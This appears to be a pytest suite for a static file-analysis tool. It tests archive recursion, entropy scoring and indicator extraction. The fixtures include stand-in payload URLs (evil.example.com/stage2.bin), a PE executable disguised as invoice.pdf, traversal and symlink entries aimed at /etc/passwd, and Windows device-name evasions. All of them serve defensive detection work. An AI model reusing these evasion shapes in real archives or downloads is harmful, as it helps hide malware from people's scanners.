    report = analyse(write("disk.vhdx", b"vhdxfile" + b"\x00" * 256))
    notes = " ".join(_archive_data(report)["parse_errors"])
    assert "not opened" in notes
    assert report.children == []


def test_a_container_that_will_not_open_is_a_fact_about_the_sample(write):
    """A truncated ZIP and a PE wearing a .zip extension both land here, and
    neither is a failure of the scan."""
    report = analyse(write("broken.zip", b"PK\x03\x04" + b"\x00" * 64))
    assert _archive_data(report)["parse_errors"]
    assert report.children == []


def test_severity_propagates_out_of_a_container(write):
    """The case recursion exists for: a gate that scored the wrapper rather
    than its contents would exit clean on an installer carrying a dropper."""
    inner = _zip_bytes([("invoice.pdf", b"MZ" + b"\x00" * 1024)])
    report = analyse(write("outer.zip", _zip_bytes([("nested.zip", inner)])))

    assert report.findings == [] or all(
        f["severity"] != "high" for f in report.findings)
    assert report.severity == "high"
    assert report.to_dict()["children"][0]["children"][0]["severity"] == "high"


def test_recursion_can_be_switched_off(write):
    body = _zip_bytes([("payload.exe", build_pe())])
    report = analyse(write("bundle.zip", body),
                     config={**DEFAULT_CONFIG, "archive_recursion": False})
    assert "archive" not in report.data
    assert report.children == []


def test_a_name_that_normalises_back_inside_is_still_refused(tmp_path):
    """`lib/../a.bin` resolves to a path inside the root, so the escape check
    alone would allow it. It is refused anyway: an entry name that needs
    normalising is not a name an ordinary archive carries, and the two checks
    overlap on purpose so that neither is load-bearing alone."""
    assert archives_module.safe_member_path(tmp_path, "lib/../a.bin") is None
    assert archives_module.safe_member_path(tmp_path, "a.bin") is not None


def test_a_symlinked_directory_inside_the_root_is_refused(tmp_path):
    """The case the resolve check exists for, and the one no string test
    catches: the classic tar attack writes a symlink entry first and an
    ordinary-looking entry through it second. The name has no `..` and is not
    absolute, and it still lands outside."""
    root, elsewhere = tmp_path / "staging", tmp_path / "elsewhere"
    root.mkdir()
    elsewhere.mkdir()
    try:
        (root / "evil").symlink_to(elsewhere, target_is_directory=True)
    except OSError:
        pytest.skip("this platform will not create a symlink without privileges")

    assert archives_module.safe_member_path(root, "evil/payload.bin") is None


def test_a_forged_declared_size_does_not_invent_a_bomb(write):
    """The ratio is computed from bytes written, so a container claiming its
    members are enormous cannot make itself look like a bomb - and, the other
    way round, cannot hide one by understating them."""
    body = bytearray(_zip_bytes([("small.bin", b"a" * 64)]))
    # Overwrite the uncompressed size in both the local header and the central
    # directory with a number no part of this file supports.
    for marker, offset in ((b"PK\x03\x04", 22), (b"PK\x01\x02", 24)):
        at = body.find(marker)
        struct.pack_into("<I", body, at + offset, 50_000_000)
    report = analyse(write("liar.zip", bytes(body)),
                     config={**DEFAULT_CONFIG, "archive_ratio_floor_bytes": 1})

    entry = _archive_data(report)["entries"][0]
    assert entry["declared_size"] == 50_000_000
    assert entry["bytes_staged"] == 64
    assert "archive_expansion_ratio" not in {f["key"] for f in report.findings}


# What the rendered report says about a container
#
# Found by running the tool on a real archive rather than by reading the code:
# `scan` recursed into a DOCX inside a ZIP, analysed twenty-eight parts, and
# printed the container's own findings and nothing else.


def _rendered(report):
    return cli.render_human(report)


def test_the_report_lists_what_was_inside(write):
    body = _zip_bytes([("setup/payload.exe", build_pe()), ("readme.txt", b"hello")])
    text = _rendered(analyse(write("bundle.zip", body)))

    assert "inside (2 file(s)" in text
    assert "setup/payload.exe" in text
    assert "readme.txt" in text


def test_the_tree_is_counted_to_its_full_depth(write):
    inner = _zip_bytes([("a.bin", b"a"), ("b.bin", b"b")])
    body = _zip_bytes([("nested.zip", inner), ("c.bin", b"c")])
    text = _rendered(analyse(write("outer.zip", body)))

    # Two at the top, two inside the nested one: four, not two.
    assert "inside (4 file(s)" in text
    assert "a.bin" in text and "b.bin" in text


@needs_pefile
def test_a_members_findings_are_named_on_its_line(write):
    body = _zip_bytes([("payload.exe", build_pe())])
    text = _rendered(analyse(write("bundle.zip", body)))
    line = next(l for l in text.splitlines() if "payload.exe" in l)
    assert "no_imports" in line


@needs_pefile
def test_a_member_whose_analysis_came_back_short_says_so(write, monkeypatch):
    """The errors block belongs to the container. A member that could not be
    fully analysed has to say so on its own line or the absence is invisible."""
    monkeypatch.setattr(pe_module, "HAVE_PEFILE", False)
    body = _zip_bytes([("payload.exe", build_pe())])
    text = _rendered(analyse(write("bundle.zip", body)))
    line = next(l for l in text.splitlines() if "payload.exe" in l)
    assert "(incomplete)" in line


def test_the_findings_header_scores_this_file_and_not_its_contents():
    """`report.severity` includes everything inside, which is right for the
    exit code and wrong as a label above a list of this file's own findings.

    Built by hand rather than from a fixture. This is a question about the
    renderer, and the two attempts to produce the case from real containers
    both failed for reasons about entropy: a ZIP carrying a PE has no findings
    of its own, so the header was absent whatever the renderer did, and a TAR
    of random bytes scores `entropy_hotspot` at medium, which is the very
    number the test is trying to keep out of the header."""
    parent = Report(path="/x/bundle.tar", filename="bundle.tar", size_bytes=1000)
    parent.findings.append(mk_finding("test", "example_low", "a small thing", "low"))
    child = Report(path="bundle.tar!/payload.exe", filename="payload.exe",
                   size_bytes=100)
    child.findings.append(mk_finding("test", "example_medium", "a bigger thing",
                                     "medium"))
    parent.children.append(child)

    text = cli.render_human(parent)
    assert parent.severity == "medium", "the member should carry medium"
    assert max_severity(parent.findings) == "low", "the container should not"
    assert "findings (low max)" in text
    assert "findings (medium max)" not in text
    assert "payload.exe" in text


def test_a_long_member_list_is_capped_and_says_where_the_rest_is(write):
    """Counting the lines rather than reading the message. The message said
    `+16 more` whether or not the list was actually capped, so a version that
    printed all forty still claimed to have hidden sixteen."""
    body = _zip_bytes([(f"member{i:03d}.bin", b"x") for i in range(40)])
    text = _rendered(analyse(write("many.zip", body)))

    shown = [line for line in text.splitlines() if ".bin" in line]
    assert len(shown) == 24, len(shown)
    assert "+16 more, in --json" in text


def test_a_file_with_nothing_inside_it_says_nothing_about_insides(write):
    text = _rendered(analyse(write("plain.bin", b"hello world" * 100)))
    assert "inside (" not in text


def test_a_compressed_container_is_not_scored_on_its_own_entropy(write):
    """Deflate output is incompressible by construction, so every ZIP scores
    about 8.0 and the finding carries no information. The numbers stay in the
    report; the finding is withheld, and the report says it was."""
    body = _zip_bytes([("a.bin", os.urandom(4096))])
    report = analyse(write("bundle.zip", body))
    entropy = report.data["entropy"]

    assert entropy["overall_ratio"] > 0.9
    assert entropy["whole_file_finding_withheld"] == "compressed format"
    assert "high_file_entropy" not in {f["key"] for f in report.findings}
    assert "measuring the compression" in _rendered(report)


def test_an_uncompressed_container_is_still_scored(write):
    """A TAR is not compressed, so its entropy still describes its contents
    and the finding is not withheld.

    Half a megabyte rather than forty kilobytes: tar pads to a 10 KB block,
    and at 40 KB that padding pulled the whole-file ratio to 0.874, below the
    threshold. The first version of this test read that as the rule working
    when it was the fixture being too small."""
    body = _tar_bytes([("a.bin", os.urandom(500_000))])
    report = analyse(write("bundle.tar", body))

    assert report.data["entropy"]["whole_file_finding_withheld"] is None
    assert report.data["entropy"]["overall_ratio"] > 0.9
    assert "high_file_entropy" in {f["key"] for f in report.findings}


def test_an_ordinary_file_is_still_scored(write):
    report = analyse(write("packed.bin", os.urandom(40000)))
    assert report.data["entropy"]["whole_file_finding_withheld"] is None
    assert "high_file_entropy" in {f["key"] for f in report.findings}


@pytest.mark.parametrize("name,body,family", [
    ("image.png", b"\x89PNG\r\n\x1a\n" + bytes(512), "png"),
    ("photo.jpg", b"\xff\xd8\xff\xe0" + bytes(512), "jpeg"),
    ("anim.gif", b"GIF89a" + bytes(512), "gif"),
    ("old.gif", b"GIF87a" + bytes(512), "gif"),
    ("icon.bmp", b"BM" + bytes(512), "bmp"),
    ("doc.xml", b"<?xml version='1.0'?><a/>" + b" " * 512, "xml"),
    ("note.rtf", b"{\\rtf1\\ansi" + b" " * 512, "rtf"),
])
def test_the_table_knows_the_formats_a_document_is_made_of(write, name, body, family):
    """25 of the 29 members of one ordinary DOCX came back
    `unrecognised_format`, and 53.1% of a System32 sample did. That is a table
    too thin for the platform rather than a corpus full of mysteries."""
    report = analyse(write(name, body))
    assert report.data["filetype"]["family"] == family
    assert "unrecognised_format" not in {f["key"] for f in report.findings}


def test_a_compressed_image_is_not_scored_on_its_own_entropy(write):
    """The same argument the containers make. A PNG is deflate output, so its
    whole-file entropy measures the codec, and the finding says only that it
    was compressed - which its own magic number already said."""
    body = b"\x89PNG\r\n\x1a\n" + os.urandom(40000)
    report = analyse(write("image.png", body))

    assert report.data["entropy"]["overall_ratio"] > 0.9
    assert report.data["entropy"]["whole_file_finding_withheld"] == "compressed format"
    assert "high_file_entropy" not in {f["key"] for f in report.findings}


def test_a_pdf_is_not_scored_on_its_own_entropy(write):
    """Added on measurement rather than on principle, and the principle would
    have argued the other way: a PDF is a text skeleton around compressed
    object streams, not a compressed stream. Over 113 real PDFs the whole-file
    ratio had a median of 0.996 of random and `high_file_entropy` fired on
    94.7% of them. A finding that fires on nineteen files in twenty of a
    format is describing the format."""
    body = b"%PDF-1.7\n" + os.urandom(300_000) + b"\n%%EOF\n"
    report = analyse(write("manual.pdf", body))

    assert report.data["filetype"]["family"] == "pdf"
    assert report.data["entropy"]["overall_ratio"] > 0.9
    assert report.data["entropy"]["whole_file_finding_withheld"] == "compressed format"
    assert "high_file_entropy" not in {f["key"] for f in report.findings}


def test_a_hot_region_inside_a_pdf_still_fires(write):
    """Deliberately unchanged, and the one case worth stating twice. A text
    PDF carrying one compressed stream is an ordinary PDF, and it is also the
    shape an embedded payload would take. It was measured at 4.4% of 113 real
    PDFs, which is recorded rather than tuned away: there is no malicious
    corpus here to weigh the other side."""
    body = (b"%PDF-1.7\n" + b"1 0 obj\n<< /Type /Catalog >>\nendobj\n" * 400
            + b"stream\n" + os.urandom(20_000) + b"\nendstream\n"
            + b"2 0 obj\n<< /Type /Page >>\nendobj\n" * 400 + b"%%EOF\n")
    report = analyse(write("report.pdf", body))

    assert report.data["entropy"]["overall_ratio"] < 0.9
    assert "entropy_hotspot" in {f["key"] for f in report.findings}


def test_a_hot_region_inside_a_compressed_format_still_fires(write):
    """Withholding the whole-file finding does not withhold the windowed one.
    An appended payload in a PNG is exactly the shape `entropy_hotspot`
    exists for."""
    body = b"\x89PNG\r\n\x1a\n" + bytes(40000) + os.urandom(20000)
    report = analyse(write("image.png", body))
    assert "entropy_hotspot" in {f["key"] for f in report.findings}


def test_a_member_is_incomplete_relative_to_the_run(write, monkeypatch):
    """One missing optional parser marked all twenty-nine members of an
    ordinary DOCX. A marker that fires on everything marks nothing, and the
    container's errors block already states a run-wide fact once."""
    monkeypatch.setattr(rules_module, "HAVE_YARA", False)
    monkeypatch.setattr(rules_module, "BUNDLED_RULES", RULE_DIR)
    body = _zip_bytes([("a.bin", b"a"), ("b.bin", b"b")])
    report = analyse(write("bundle.zip", body))
    text = cli.render_human(report)

    assert "yara" in report.errors, "the container should report it once"
    assert "(incomplete)" not in text, text


def test_members_can_be_staged_somewhere_the_caller_chooses(write, tmp_path,
                                                           monkeypatch):
    """The default is the system temporary directory, which is the right
    default and an expensive one on Windows: an endpoint scanner inspects
    every executable-shaped file written there, and these archive tests took
    one machine's suite from 37 seconds to 216 while costing 0.86 on another.
    """
    chosen = tmp_path / "scratch"
    chosen.mkdir()

    # Watching the call rather than the directory afterwards. A directory that
    # is empty when the scan ends looks the same whether it was used and
    # cleaned up or never used at all, and the first version of this test
    # could not tell those apart.
    seen = {}
    real = tempfile.mkdtemp

    def spy(suffix=None, prefix=None, dir=None):
        seen["dir"] = dir
        return real(suffix, prefix, dir)

    monkeypatch.setattr(tempfile, "mkdtemp", spy)
    body = _zip_bytes([("payload.exe", build_pe())])
    report = analyse(write("bundle.zip", body),
                     config={**DEFAULT_CONFIG, "archive_staging_dir": str(chosen)})

    assert seen["dir"] == str(chosen)
    assert [c.filename for c in report.children] == ["payload.exe"]
    # Used and then removed, wherever it lives.
    assert list(chosen.iterdir()) == []


def test_a_staging_directory_that_is_not_a_string_falls_back(write):
    """A path written as a number is a config mistake, not an instruction."""
    body = _zip_bytes([("a.bin", b"a")])
    report = analyse(write("bundle.zip", body),
                     config={**DEFAULT_CONFIG, "archive_staging_dir": 5})
    assert [c.filename for c in report.children] == ["a.bin"]
    assert "archive_staging_dir" in " ".join(validate_config(
        {**DEFAULT_CONFIG, "archive_staging_dir": 5}))


# Indicators that are not destinations
#
# Measured over 1,200 ordinary Linux files: 42.1% carried a URL and 57.2% of
# the mentions were licence, standards or translation text. Of 98 distinct
# dotted quads, 83.9% were ASN.1 object identifiers from certificate code.
# The same shape appears on Windows as XML namespaces: twenty of the
# twenty-nine parts of one ordinary DOCX reported a URL, all of them schema
# declarations.


def _strings_data(report):
    return report.data["strings"]


def test_a_licence_url_is_not_an_indicator(write):
    body = b"\x00Distributed under https://www.gnu.org/licenses/gpl.html\x00"
    report = analyse(write("tool.bin", body))

    assert "urls_present" not in {f["key"] for f in report.findings}
    # Counted, not removed: the value is still in the report.
    assert _strings_data(report)["urls"] == ["https://www.gnu.org/licenses/gpl.html"]
    assert _strings_data(report)["urls_boilerplate"] == 1


def test_a_real_url_beside_boilerplate_still_fires_and_says_what_was_set_aside(write):
    body = (b"\x00https://www.gnu.org/licenses/gpl.html\x00"
            b"\x00http://evil.example.com/stage2.bin\x00")
    report = analyse(write("tool.bin", body))

    finding = next(f for f in report.findings if f["key"] == "urls_present")
    assert "evil.example.com" in finding["detail"]
    assert "gnu.org" not in finding["detail"]
    assert "1 boilerplate or identifier(s) set aside" in finding["detail"]


def test_both_spellings_of_a_notice_are_boilerplate(write):
    """The same licence appears under http and https across a distribution,
    and a list carrying both spellings of every entry is a list somebody
    maintains wrongly."""
    body = (b"\x00http://www.gnu.org/licenses/\x00"
            b"\x00https://www.gnu.org/licenses/\x00")
    report = analyse(write("tool.bin", body))
    assert _strings_data(report)["urls_boilerplate"] == 2
    assert "urls_present" not in {f["key"] for f in report.findings}


def test_a_code_host_is_not_boilerplate(write):
    """Deliberately absent from the list: github and the paste sites host
    licences and payloads in equal measure."""
    body = b"\x00https://raw.githubusercontent.com/x/y/main/stage2.ps1\x00"
    report = analyse(write("tool.bin", body))
    assert "urls_present" in {f["key"] for f in report.findings}
    assert _strings_data(report)["urls_boilerplate"] == 0


def test_an_object_identifier_is_not_an_address(write):
    """`2.5.29.15` is the X.509 key-usage extension. Certificate code is full
    of them, and 83.9% of the dotted quads in an ordinary corpus were arcs."""
    body = b"\x002.5.29.15\x00\x002.5.29.19\x00"
    report = analyse(write("tool.bin", body))

    assert "ipv4_present" not in {f["key"] for f in report.findings}
    assert _strings_data(report)["ipv4"] == ["2.5.29.15", "2.5.29.19"]
    assert _strings_data(report)["ipv4_oid_shaped"] == 2


def test_the_resolvers_that_look_like_arcs_survive(write):
    """The reason the rule is a prefix list rather than a shape. "First octet
    under 3 and second under 40" describes an OID arc, and also describes
    1.1.1.1 and 1.0.0.1, which are real resolvers that turn up in real
    configuration."""
    body = b"\x00nameserver 1.1.1.1\x00\x00fallback 1.0.0.1\x00"
    report = analyse(write("resolv.bin", body))

    finding = next(f for f in report.findings if f["key"] == "ipv4_present")
    assert "1.1.1.1" in finding["detail"]
    assert _strings_data(report)["ipv4_oid_shaped"] == 0


def test_a_long_identifier_is_not_four_addresses(write):
    """`\\b` sits happily in the middle of a dotted run, so the old pattern
    read addresses out of `1.3.6.1.5.5.7.3.1`. This is a correctness fix
    rather than a policy one: the values were never there."""
    body = b"\x00oid 1.3.6.1.5.5.7.3.1 server\x00"
    report = analyse(write("cert.bin", body))
    assert _strings_data(report)["ipv4"] == []


def test_a_version_number_is_still_reported_as_an_address(write):
    """Recorded rather than fixed. `14.0.0.0` is a valid dotted quad and a
    Word version, and nothing in a string table distinguishes them. The cost
    is one `low` finding on a document; the alternative is a rule that would
    also discard a real address in 14.x."""
    body = b"\x00<Application>14.0.0.0</Application>\x00"
    report = analyse(write("doc.bin", body))
    assert "ipv4_present" in {f["key"] for f in report.findings}


def test_emptying_the_lists_restores_the_old_behaviour(write):
    """Both exclusions are config, so a caller who disagrees with the
    measurement can have every value counted."""
    body = b"\x00https://www.gnu.org/licenses/gpl.html\x00\x002.5.29.15\x00"
    report = analyse(write("tool.bin", body),
                     config={**DEFAULT_CONFIG, "ioc_boilerplate_urls": [],
                             "ioc_oid_prefixes": []})
    keys = {f["key"] for f in report.findings}
    assert "urls_present" in keys and "ipv4_present" in keys


def test_a_list_with_a_number_in_it_is_reported(write):
    """A list containing a number is compared against a string and silently
    never matches, which is the quiet kind of wrong the accessors exist for."""
    problems = validate_config({**DEFAULT_CONFIG, "ioc_oid_prefixes": ["1.", 5]})
    assert any("ioc_oid_prefixes" in p for p in problems)


# A URL cut in half by strings_max_length. v0.5.4, and v0.7.1.
#
# v0.5.4 stopped a value cut by the ceiling from being reported. v0.7.1
# stopped cutting values that have a break near them: a long run is read in
# blocks, cut at the last space, quote or angle bracket, so each token is
# read once and whole. What is still cut is one token longer than the
# ceiling with no break in it, and the v0.5.4 rule still applies there.

def test_a_url_past_the_ceiling_is_read_whole(write):
    """The defect a real DOCX exposed in v0.5.4 left `http://sche` behind;
    v0.5.4 dropped it, and the second URL was simply lost. Both are read."""
    run = (b"http://schemas.example/one " + b"x" * 25 + b" "
           + b"http://schemas.example/two")
    report = analyse(write("header1.xml", b"\x00" + run + b"\x00"),
                     config={**DEFAULT_CONFIG, "strings_max_length": 64})
    data = _strings_data(report)

    assert data["urls"] == ["http://schemas.example/one", "http://schemas.example/two"]
    assert data["indicators_fragments"] == 0
    assert "2 URL(s)" in next(f for f in report.findings if f["key"] == "urls_present")["detail"]


def test_a_url_cut_in_half_by_the_ceiling_is_not_an_indicator(write):
    """The v0.5.4 rule, where it still applies: a token longer than the
    ceiling with no break in it is cut, and the half value against the cut
    is ours, not the file's."""
    # One token from the space to the end: no break in it, longer than the
    # ceiling, and the second URL straddling where the cut lands.
    run = (b"http://schemas.example/one " + b"x" * 40 + b"=http://schemas.example/two"
           + b"y" * 60)
    report = analyse(write("header1.xml", b"\x00" + run + b"\x00"),
                     config={**DEFAULT_CONFIG, "strings_max_length": 64})
    data = _strings_data(report)

    assert data["urls"] == ["http://schemas.example/one"]
    assert data["indicators_fragments"] == 1
    assert data["tokens_cut"] == 1
    finding = next(f for f in report.findings if f["key"] == "urls_present")
    assert "1 URL(s)" in finding["detail"]


def test_the_docx_case_end_to_end(write):
    """What the real report.docx did in v0.5.4: a part header of namespace
    declarations past the ceiling. Every whole URL in it is a schema, and
    now both are read whole and set aside as boilerplate, so the part is not
    interesting and says nothing."""
    run = (b'<hdr xmlns:a="http://www.gnu.org/licenses/"'
           b' xmlns:b="http://schemas.microsoft.com/office/y"')
    report = analyse(write("header1.xml", b"\x00" + run + b"\x00"),
                     config={**DEFAULT_CONFIG, "strings_max_length": 64})
    data = _strings_data(report)

    assert data["urls"] == ["http://www.gnu.org/licenses/", "http://schemas.microsoft.com/office/y"]
    assert data["urls_boilerplate"] == 2
    assert data["indicators_fragments"] == 0
    assert "urls_present" not in {f["key"] for f in report.findings}


def test_being_inside_a_cut_string_does_not_disqualify_a_value(write):
    """Only the value sitting against the cut is suspect. The rest of a cut
    string is intact text and its indicators are real."""
    run = b"http://evil.example/stage2.bin " + b"y" * 200
    report = analyse(write("a.bin", b"\x00" + run + b"\x00"),
                     config={**DEFAULT_CONFIG, "strings_max_length": 64})
    data = _strings_data(report)

    assert data["over_length"] == 1
    assert data["urls"] == ["http://evil.example/stage2.bin"]
    assert data["indicators_fragments"] == 0
    assert "urls_present" in {f["key"] for f in report.findings}
    # The ceiling bit, so the cut is reported. It set nothing aside, so it
    # does not say it set nothing aside.
    line = next(p for p in data["parse_errors"] if "strings_max_length" in p)
    assert "setting aside" not in line


def test_a_value_ending_an_uncut_string_is_an_indicator(write):
    """What disqualifies the value is the cut, not its position. A string
    that ended because the file said so ends on a whole value."""
    report = analyse(write("a.bin", b"\x00http://evil.example/stage2.bin\x00"),
                     config={**DEFAULT_CONFIG, "strings_max_length": 64})
    data = _strings_data(report)

    assert data["over_length"] == 0
    assert data["urls"] == ["http://evil.example/stage2.bin"]
    assert data["indicators_fragments"] == 0


def test_every_indicator_kind_is_read_past_the_ceiling(write):
    """A path is read in blocks the way a URL is, so the rule is about runs
    rather than URLs."""
    run = b"/usr/bin/one " + b"x" * 20 + b" /usr/local/share/long/path/here"
    data = _strings(write("a.bin", b"\x00" + run + b"\x00"),
                    config={**DEFAULT_CONFIG, "strings_max_length": 64})
    assert data["unix_paths"] == ["/usr/bin/one", "/usr/local/share/long/path/here"]
    assert data["indicators_fragments"] == 0


def test_every_indicator_kind_is_cut_by_the_same_ceiling(write):
    """Where a cut still happens it treats every kind alike, and the match
    group is what gets measured, which matters for the one pattern whose
    value is a group rather than the whole match."""
    run = b"/usr/bin/one " + b"x" * 40 + b"=/usr/local/share/long/path/here" + b"y" * 60
    data = _strings(write("a.bin", b"\x00" + run + b"\x00"),
                    config={**DEFAULT_CONFIG, "strings_max_length": 64})
    assert data["unix_paths"] == ["/usr/bin/one"]
    assert data["indicators_fragments"] == 1


def test_the_cut_line_says_how_many_indicators_it_set_aside(write):
    """Beside the cause rather than on its own line: the count means nothing
    without the ceiling that produced it."""
    # One token from the space to the end: no break in it, longer than the
    # ceiling, and the second URL straddling where the cut lands.
    run = (b"http://schemas.example/one " + b"x" * 40 + b"=http://schemas.example/two"
           + b"y" * 60)
    data = _strings(write("header1.xml", b"\x00" + run + b"\x00"),
                    config={**DEFAULT_CONFIG, "strings_max_length": 64})

    line = next(p for p in data["parse_errors"] if "strings_max_length" in p)
    assert "1 token(s) longer than strings_max_length" in line
    assert "setting aside 1 indicator(s) left incomplete by the cut" in line


def test_a_file_with_no_cut_strings_says_nothing_about_fragments(write):
    """The line appears because a ceiling bit, so an ordinary file carries
    neither half of it."""
    data = _strings(write("a.bin", b"\x00http://evil.example/x\x00"))
    assert data["indicators_fragments"] == 0
    assert not any("setting aside" in p for p in data.get("parse_errors") or [])


# An external review, verified before it was believed
#
# Three P1 claims about archive members, from a static review that did not
# run anything. All three reproduced; the third reproduced only once the
# fixture stopped lying, because `zipfile` silently drops an encryption flag
# set on write. Two more defects of the same family turned up while fixing
# them: tar link entries, and members named after Windows devices.

import warnings as _warnings

_PE_BYTES = b"MZ" + b"\x00" * 1024
_LETTER = b"an ordinary letter about nothing in particular " * 20


def _zip_with_duplicates(entries):
    """`_zip_bytes`, quiet about the duplicate names it is asked to write."""
    with _warnings.catch_warnings():
        _warnings.simplefilter("ignore")
        return _zip_bytes(entries)


def _child_families(report):
    return sorted((child.data.get("filetype") or {}).get("family") or "unknown"
                  for child in report.children)


@pytest.mark.parametrize("order", ["payload first", "payload second"])
def test_two_entries_with_one_name_are_both_analysed(write, order):
    """The defect: both entries were written to the same file, the second
    overwrote the first, and recursion analysed whichever came last twice.
    Put the payload first and it was never seen at all."""
    pair = [("invoice.pdf", _PE_BYTES), ("invoice.pdf", _LETTER)]
    if order == "payload second":
        pair.reverse()
    report = analyse(write("bundle.zip", _zip_with_duplicates(pair)))

    assert len(report.children) == 2
    assert _child_families(report) == ["pe", "unknown"]
    assert report.severity == "high"


def test_names_that_differ_only_in_case_are_both_analysed(write):
    """The same collision on a case-insensitive filesystem, which is where
    the person opening the archive most likely is. The names do not even
    match, so nothing that compared them as strings would have noticed."""
    body = _zip_bytes([("Invoice.pdf", _PE_BYTES), ("invoice.pdf", _LETTER)])
    report = analyse(write("bundle.zip", body))

    assert _child_families(report) == ["pe", "unknown"]
    assert report.severity == "high"


def test_a_shared_name_is_reported_as_well_as_survived(write):
    """Analysing both is the fix. What remains is the ambiguity: an
    extractor keeps one file per name, so what a person gets depends on
    their tool. `low`, because appending to a ZIP without rewriting it makes
    the same shape innocently."""
    body = _zip_with_duplicates([("a.txt", b"one" * 20), ("a.txt", b"two" * 20),
                                 ("B.txt", b"three" * 20), ("b.txt", b"four" * 20),
                                 ("c.txt", b"five" * 20)])
    report = analyse(write("bundle.zip", body))
    archive = _archive_data(report)

    assert archive["duplicate_names"] == 1
    assert archive["case_collisions"] == 1
    finding = next(f for f in report.findings if f["key"] == "archive_duplicate_entry")
    assert finding["severity"] == "low"
    assert "1 exactly, 1 by case only" in finding["detail"]


def test_an_ordinary_archive_has_no_shared_names(write):
    report = analyse(write("bundle.zip", _zip_bytes([("a.txt", b"one" * 20),
                                                     ("dir/a.txt", b"two" * 20)])))
    assert _archive_data(report)["duplicate_names"] == 0
    assert "archive_duplicate_entry" not in {f["key"] for f in report.findings}


@pytest.mark.parametrize("raw,expected", [
    ("invoice.pdf", "invoice.pdf"),
    ("deep/dir/invoice.pdf", "invoice.pdf"),
    ("deep\\dir\\invoice.pdf", "invoice.pdf"),
    ("NUL", "_NUL"),
    ("nul.txt", "_nul.txt"),
    ("COM1", "_COM1"),
    ("lpt9.log", "_lpt9.log"),
    ("CONIN$", "_CONIN$"),
    ("COM¹", "_COM¹"),
    ("a.pdf:hidden", "a.pdf_hidden"),
    ("what?.exe", "what_.exe"),
    ("evil.exe. ", "evil.exe"),
    ("dir/", "member"),
    ("...", "member"),
])
def test_a_member_is_written_under_a_name_every_filesystem_keeps(raw, expected):
    """A member called `NUL` was written to the null device on Windows, then
    failed `is_file()` and was skipped without a word. `a.pdf:hidden` writes
    an alternate data stream. Windows strips a trailing dot, so `evil.exe.`
    becomes something else on disk. Each is a member the sample could hide
    from analysis by choosing its name, and only Windows would show it."""
    assert archives_module.staging_name(raw) == expected


def test_a_long_member_name_keeps_its_extension(write):
    name = archives_module.staging_name("x" * 400 + ".pdf")
    assert len(name) <= 120 and name.endswith(".pdf")


def test_a_member_keeps_the_extension_its_disguise_depends_on(write):
    """The reason the slot keeps the sample's base name rather than calling
    every member `member`: `extension_mismatch` reads the extension, and
    renaming members would hide the very disguise it exists to find."""
    report = analyse(write("bundle.zip", _zip_bytes([("invoice.pdf", _PE_BYTES)])))
    child = report.children[0]
    assert child.filename == "invoice.pdf"
    assert "extension_mismatch" in {f["key"] for f in child.findings}


def _encrypted_zip(count):
    """A ZIP of `count` encrypted entries, with the flag set in the bytes.

    `zipfile` silently drops an encryption flag set on write, which is why
    the first reproduction of this defect reported that it did not exist."""
    raw = bytearray(_zip_bytes([(f"m{i}.bin", b"x") for i in range(count)]))
    for marker, flag_at in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        at = raw.find(marker)
        while at >= 0:
            raw[at + flag_at] |= 0x01
            at = raw.find(marker, at + 4)
    return bytes(raw)


def test_encrypted_entries_count_against_the_listing_limit(write):
    """3,000 encrypted entries against a cap of 10 were all recorded and
    `truncated` stayed false, because the cap counted only what was
    unpacked and an encrypted member is never unpacked."""
    report = analyse(write("locked.zip", _encrypted_zip(300)),
                     config={**DEFAULT_CONFIG, "archive_max_listed_entries": 10})
    archive = _archive_data(report)

    assert len(archive["entries"]) <= 10
    assert archive["truncated"] is True
    assert any("listing limit" in problem for problem in archive["parse_errors"])


def test_directory_entries_count_against_the_listing_limit(write):
    """Directories were skipped before any budget was consulted, so an
    archive of nothing but directories was walked to the end however long it
    was."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for index in range(200):
            archive.writestr(f"d{index}/", b"")
        archive.writestr("last.txt", b"the only file")
    report = analyse(write("dirs.zip", buffer.getvalue()),
                     config={**DEFAULT_CONFIG, "archive_max_listed_entries": 10})

    assert _archive_data(report)["truncated"] is True
    assert report.children == []


def test_tar_link_entries_count_against_the_listing_limit(write):
    """Not in the review: the tar reader had the same shape. Each link
    entry added a refusal record and never touched the budget, so 3,000
    links produced 3,000 records against a cap of 10. `TarFile` also keeps
    every member it reads in a list, so this limit bounds its memory too."""
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w") as archive:  # binary API
        for index in range(300):
            info = tarfile.TarInfo(f"l{index}")
            info.type = tarfile.SYMTYPE
            info.linkname = "/etc/passwd"
            archive.addfile(info)
    report = analyse(write("links.tar", buffer.getvalue()),
                     config={**DEFAULT_CONFIG, "archive_max_listed_entries": 10})
    archive = _archive_data(report)

    assert len(archive["refused"]) <= 10
    assert archive["truncated"] is True


def test_an_ordinary_archive_is_untouched_by_the_listing_limit(write):
    body = _zip_bytes([(f"f{i}.txt", b"content " * 10) for i in range(20)])
    report = analyse(write("bundle.zip", body))
    assert _archive_data(report)["truncated"] is False
    assert len(report.children) == 20


def test_an_oversized_central_directory_is_refused_before_zipfile_opens_it(
        write, monkeypatch):
    """`zipfile` parses the entire directory inside its constructor: 200,000
    empty entries in a 17 MB file cost 114 MB to open, before any limit here
    ran. So the size is read from the end record first, and the proof that
    the refusal happens early enough is that constructing `ZipFile` is made
    to fail."""
    body = _zip_bytes([(f"f{i}", b"") for i in range(500)])
    path = write("many.zip", body)

    def refuse(*_args, **_kwargs):
        raise AssertionError("ZipFile was constructed despite the directory limit")

    monkeypatch.setattr(archives_module.zipfile, "ZipFile", refuse)
    report = analyse(path, config={**DEFAULT_CONFIG, "archive_max_directory_bytes": 1024})
    archive = _archive_data(report)

    assert archive["truncated"] is True
    assert any("central directory" in problem and "not opened" in problem
               for problem in archive["parse_errors"])
    assert report.children == []


def test_a_central_directory_under_the_limit_is_opened(write):
    path = write("few.zip", _zip_bytes([(f"f{i}.txt", b"x" * 40) for i in range(5)]))
    report = analyse(path, config={**DEFAULT_CONFIG, "archive_max_directory_bytes": 1 << 20})
    assert len(report.children) == 5


def _zip_variants(tmp_path):
    plain = tmp_path / "plain.zip"
    plain.write_bytes(_zip_bytes([("a.txt", b"hello")]))
    commented = tmp_path / "commented.zip"
    with zipfile.ZipFile(commented, "w") as archive:
        archive.writestr("a.txt", b"hello")
        archive.comment = b"PK\x05\x06 is not where the record is " * 1000
    zip64 = tmp_path / "zip64.zip"
    with zipfile.ZipFile(zip64, "w", zipfile.ZIP_STORED) as archive:
